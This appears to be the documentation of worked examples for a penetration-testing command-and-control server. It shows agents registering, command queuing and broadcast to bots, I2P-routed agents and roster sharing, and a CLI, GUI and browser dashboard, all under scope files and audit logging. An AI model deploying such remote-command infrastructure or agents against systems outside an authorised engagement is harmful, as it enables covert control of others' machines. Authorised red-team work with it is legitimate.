# Worked examples

Everything here assumes the server is running locally with a token, and a scope
file that authorises `127.0.0.1` and `10.0.0.0/24`:

```bash
export C2_TOKEN="$(cat /run/secrets/c2-token)"   # or wherever you keep it
export API="http://127.0.0.1:8080"

cat > scope.json <<'JSON'
{
  "engagement": {"id": "PT-2026-0042", "client": "Acme",
                 "authorized_by": "you@acme", "expires": "2026-12-31"},
  "targets": ["127.0.0.1"],
  "ranges": ["10.0.0.0/24"]
}
JSON
export C2_SCOPE_FILE=./scope.json C2_ALLOW_PRIVATE_TARGETS=1
```

All authenticated calls use `-H "Authorization: Bearer $C2_TOKEN"`.

---

## 1. Status and scope

```bash
# liveness (no auth)
curl -s $API/ | jq
# {"auth_required": true, "scope_enforced": true, "service": "i2cncit-pcnc", "store_version": 3}

# status: is I2P ready, is the scope loaded, which engagement, how many bots
curl -s $API/check -H "Authorization: Bearer $C2_TOKEN" | jq
# {
#   "auth_required": true, "bots_total": 3, "engagement": "PT-2026-0042",
#   "engagement_expired": false, "i2p_ok": true, "i2p_reachable": true,
#   "magnet_file_found": true, "magnet_links": 2, "scope_loaded": true,
#   "scope_error": null, "shared_bots_folder": true
# }

# the scope actually in force
curl -s $API/scope -H "Authorization: Bearer $C2_TOKEN" | jq
# {"loaded": true, "targets": ["127.0.0.1"], "ranges": ["10.0.0.0/24"],
#  "engagement": {...}, "error": null, "enforced": true}
```

## 2. A bot joins the roster

Bots register themselves. The response records the address the C2 can dial,
which is the socket peer's address plus the agent's reported port:

```bash
curl -sX POST $API/register -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' \
     -d '{"botid": "lab-pc_0a1b2c3d4e", "addr": "10.0.0.7:8080"}'
# {"addr": "10.0.0.7:8080", "botid": "lab-pc_0a1b2c3d4e", "status": "registered"}
```

Registering from an address outside the engagement is refused:

```bash
curl -s -o /dev/null -w '%{http_code}\n' -X POST $API/register \
     -H "Authorization: Bearer $C2_TOKEN" -H 'Content-Type: application/json' \
     -d '{"botid": "not-mine_1"}'      # from 10.9.9.9
# 403
```

## 3. Queue a command for one bot

```bash
BOT="lab-pc_0a1b2c3d4e"      # exactly what the agent prints as BOT_ID

curl -sX POST $API/sendcmd -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' \
     -d "{\"botid\": \"$BOT\", \"cmd\": \"ps:Get-Date\"}" | jq
# {"botid": "lab-pc_0a1b2c3d4e", "status": "Command set."}
```

Read it back the way the agent does — the `id` is what makes a re-queued
command run again:

```bash
curl -s $API/getcmd/$BOT -H "Authorization: Bearer $C2_TOKEN" | jq
# {"botid": "lab-pc_0a1b2c3d4e", "cmd": "ps:Get-Date", "id": "...:1", "owner": "..."}
```

## 4. Queue a command for every bot

`/runall` queues one command under the special bot id `*`; every bot that polls
receives it until it is overridden or cleared.

```bash
curl -sX POST $API/runall -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' -d '{"cmd": "whoami"}' | jq
# {"broadcast": "*", "status": "Broadcast command queued."}

curl -s $API/getcmd/any-bot-ever -H "Authorization: Bearer $C2_TOKEN" | jq
# {"cmd": "whoami", "id": "*:1", "owner": "*", "botid": "any-bot-ever"}

# per-bot commands still win
curl -sX POST $API/sendcmd -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' \
     -d '{"botid": "lab-pc_0a1b2c3d4e", "cmd": "ipconfig"}' | jq

# stop the broadcast
curl -sX POST $API/clearcmd -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' -d '{"botid": "*"}' | jq
# {"cleared": true, "target": "*"}
```

## 5. Push a command to live bots right now

`/broadcast` dials every in-scope roster entry concurrently on `POST /run`, and
reports both what it could not reach and what it skipped for scope:

```bash
curl -sX POST $API/broadcast -H "Authorization: Bearer $C2_TOKEN" \
     -H 'Content-Type: application/json' -d '{"cmd": "hostname"}' | jq
# {"failed": ["10.0.0.9 (ConnectionError)"], "out_of_scope": ["10.9.9.9"],
#  "sent": 2, "total": 3}
```

`out_of_scope` lists entries the server refused to contact, by name, so nothing
happens silently.

## 6. Heartbeat

```bash
curl -s $API/heartbeat -H "Authorization: Bearer $C2_TOKEN" | jq
# {"alive": ["10.0.0.5", "10.0.0.7:8080"], "count": 2, "out_of_scope": ["10.9.9.9"]}
```

This pings the rostered hosts with a bounded, reused worker pool: a single
request no longer builds a fresh pool and fresh connections, and one dead host
cannot stall the rest.

## 7. Read the audit trail

```bash
curl -s "$API/audit?limit=5" -H "Authorization: Bearer $C2_TOKEN" | jq
# {"records": [
#   {"action": "sendcmd", "detail": "7 bytes", "operator": "you@acme",
#    "result": "queued", "scope_allowed": true, "target": "lab-pc_0a1b2c3d4e",
#    "ts": "2026-11-27T09:15:22.104Z"},
#   {"action": "register_denied", "operator": "you@acme", "result": "out of scope",
#    "scope_allowed": false, "target": "10.9.9.9", "ts": "..."}
# ]}
```

## 8. The operator CLI

```bash
python3 cli.py --target 10.0.0.5 status
# C2 status
#   host                     127.0.0.1
#   port                     8080
#   engagement               PT-2026-0042
#   engagement_expired       False
#   i2p_ok                   True
#   bots_total               3
#   scope_loaded             True

python3 cli.py bots
# 3 bots
#   10.0.0.5
#   10.0.0.7:8080
#   lab-pc_0a1b2c3d4e

python3 cli.py send lab-pc_0a1b2c3d4e "ps:Get-Date"
python3 cli.py runall "whoami"
python3 cli.py push "hostname"
python3 cli.py clear lab-pc_0a1b2c3d4e
python3 cli.py audit --limit 25
python3 cli.py anything --json          # machine readable
```

Saved targets live in `c2_ips.json` (mode `0600`, git-ignored):

```bash
python3 cli.py targets add 10.0.0.6
python3 cli.py targets list
python3 cli.py --target 10.0.0.6:8080 bots
```

## 9. I2P roster sharing

```text
# shared_bots/local.txt -- one identifier per line, "#" comments allowed
10.0.0.5
edge.acme.example.com
```

1. Create a torrent for `shared_bots/` in `i2psnark`
   (`http://127.0.0.1:7657/i2psnark/`).
2. Copy the magnet link and distribute it, or add peers' links to
   `magnet_links.txt`.
3. The server adds each magnet once per sync pass, using the CSRF nonce the
   router console requires, and merges the downloaded rosters into `bots.txt`.

If the console is protected, set `C2_I2P_ROUTER_AUTH` to a `Basic` credential.
`/check` reports `i2p_ok` only once the router is actually ready, not merely
answering on the port.

## 10. An agent over I2P

```bash
C2_URL=http://c2host.b32.i2p     # dialled through the I2P HTTP proxy
C2_TOKEN=...
C2_I2P_PROXY=http://127.0.0.1:4444
BOT_ALLOWED_C2=c2host.b32.i2p
python3 examplebotforvictim.py     # prints "Agent started as <hostname>_<mac>"
```

`.i2p` roster entries are dialled through `C2_I2P_HTTP_PROXY` and matched by
name in the scope file, because CIDR cannot apply to them.

## 11. Run the agent checklist

```bash
C2_URL=http://10.0.0.5:8080        # the C2 this agent reports to
C2_TOKEN=...                      # must match the server
C2_TOKEN_FILE=/path/to/token      # alternative to C2_TOKEN
BOT_ALLOWED_C2=10.0.0.5           # only this C2 may push
BOT_POLL_INTERVAL=10
BOT_MAX_CONCURRENT=4
BOT_REDACT_OUTPUT=1
BOT_PORT=80
python3 examplebotforvictim.py
```

On start-up the agent registers, then polls; it executes a queued command once
per change of the `id` from `/getcmd`.

---

## 12. The local GUI

```bash
# operator mode
C2_TOKEN="$C2_TOKEN" python3 gui.py --target 10.0.0.5

# view-only, for a shared screen or a wall display
C2_TOKEN="$C2_TOKEN" python3 gui.py --target 10.0.0.5 --readonly
```

What you should see, and what it should refuse to do:

| You see | Because |
| --- | --- |
| Header: connection, `[operator]`/`[read-only]`, I2P state, bot count | from `GET /check` |
| Header: `engagement: PT-2026-0042` | from `GET /check` |
| A red banner | the scope file is missing, empty or expired (`GET /scope`) |
| A bot row marked `out of scope` | the server refused to dial it; the GUI shows it rather than hiding it |
| A bot row marked `blocked` | the GUI will not offer an action on it |
| `heartbeat: 2 alive` | from `GET /heartbeat` |
| Denials in the Audit tab, in red | from `GET /audit` |
| A confirm dialog before a fleet action | it names the engagement and roster size |

Read-only mode disables Send / Queue for ALL / Push / Clear outright and
explains why, so the window can be left on a screen without being a way to run
commands by accident. `--refresh` sets the poll interval in seconds.

---

## 13. The browser dashboard

No second port to open: the dashboard is served by `pcnc.py` at `/ui/`.

```bash
# restart the server with a signing secret, then open
#   http://127.0.0.1:8080/ui/
export C2_SECRET_KEY="$(python3 -c 'import secrets;print(secrets.token_urlsafe(32))')"
export C2_TOKEN="$C2_TOKEN"
python3 pcnc.py
```

The flow a browser follows, as curl:

```bash
# 1. the page redirects to the login form
curl -si $API/ui/ | head -3                # 302 -> /ui/login

# 2. sign in, keep the cookie
curl -si -c jar.txt -d "token=$C2_TOKEN" $API/ui/login | head -3

# 3. the API now answers for that session — same endpoints as the CLI
curl -s -b jar.txt $API/bots | jq

# 4. a write needs the session's CSRF token, since a browser attaches the
#    cookie automatically
curl -s -b jar.txt -H "X-CSRF-Token: $(grep -o 'csrf-token" content=.*' \
     <(curl -s -b jar.txt $API/ui/) | cut -d'"' -f4)" \
     -H 'Content-Type: application/json' -d '{"botid":"lab-pc_0a1b2c3d4e","cmd":"whoami"}' \
     -X POST $API/sendcmd | jq

# 5. bearer-token callers (CLI, GUI, agents) never need the CSRF token
curl -s -H "Authorization: Bearer $C2_TOKEN" -H 'Content-Type: application/json' \
     -d '{"botid":"lab-pc_0a1b2c3d4e","cmd":"whoami"}' -X POST $API/sendcmd | jq

# 6. sign out
curl -s -b jar.txt $API/ui/logout -o /dev/null -w '%{http_code}\n'
```

What the dashboard enforces, by inheriting the API rather than reimplementing
it:

| You see | Because |
| --- | --- |
| Nothing — redirected to sign-in | no valid session cookie or bearer token |
| A bot row marked `out of scope` | the server refused it; the UI shows it rather than hiding it |
| A red banner | the scope file is missing, empty or expired |
| A denials row in red, in Audit | `GET /audit` |
| A confirm dialog before a fleet action | it names the engagement and roster size |

`C2_SECRET_KEY` is what signs the cookie; without one, sessions do not survive
a restart (and the server logs a warning on every start).